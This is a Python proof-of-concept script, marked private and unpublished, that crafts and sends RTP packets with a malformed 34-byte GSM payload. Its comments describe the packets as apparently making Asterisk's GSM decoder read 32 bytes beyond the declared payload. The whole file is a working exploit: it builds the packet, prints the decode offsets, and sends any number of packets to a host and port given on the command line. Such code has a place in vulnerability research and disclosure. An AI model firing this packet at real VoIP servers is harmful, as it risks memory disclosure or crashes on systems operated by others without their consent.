#!/usr/bin/env python3
# Private PoC helper for R38. Do not publish.
# Emits one RTP packet whose GSM payload length is 34 bytes: one complete
# 33-byte GSM frame plus one trailing byte. Asterisk computes samples as
# floor(34/33)*160 = 160, but gsmtolin_framein() decodes at x=0 and x=33.
import argparse
import binascii
import socket
import struct

GSM_FRAME = bytes([
    0xda, 0xa6, 0xac, 0x2d, 0xa3, 0x50, 0x00, 0x49,
    0x24, 0x92, 0x49, 0x24, 0x92, 0x45, 0x04, 0x49,
    0x24, 0x92, 0x37, 0x24, 0x52, 0x00, 0x49, 0x24,
    0x92, 0x47, 0x24, 0x50, 0x80, 0x46, 0xe3, 0x6d,
    0xb8,
])
assert len(GSM_FRAME) == 33


def build_packet(seq=1, timestamp=160, ssrc=0x52433338, trailing=0x00):
    payload = GSM_FRAME + bytes([trailing & 0xff])
    header = struct.pack(
        "!BBHII",
        0x80,
        0x03,
        seq & 0xffff,
        timestamp & 0xffffffff,
        ssrc & 0xffffffff,
    )
    return header + payload


def describe():
    datalen = 34
    samples = 160 * (datalen // 33)
    flen = 65 if datalen % 65 == 0 else 33
    offsets = list(range(0, datalen, flen))
    print("datalen =", datalen)
    print("gsm_samples() budget =", samples, "(one GSM frame)")
    print("selected flen =", flen)
    print("decode offsets =", offsets)
    print("second decode at x=33 requires bytes [33,66), only [33,34) present")
    print("=> 32 bytes read beyond the declared RTP payload")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host")
    ap.add_argument("--port", type=int, default=5004)
    ap.add_argument("--count", type=int, default=1)
    ap.add_argument("--describe", action="store_true")
    args = ap.parse_args()
    describe()
    pkt = build_packet()
    print("packet hex =", binascii.hexlify(pkt).decode())
    if args.host:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        for i in range(args.count):
            s.sendto(
                build_packet(seq=1 + i, timestamp=160 * (i + 1)),
                (args.host, args.port),
            )
        s.close()
        print("sent", args.count, "packet(s) to", args.host, args.port)
    else:
        print("no --host supplied; packet not sent")


if __name__ == "__main__":
    main()
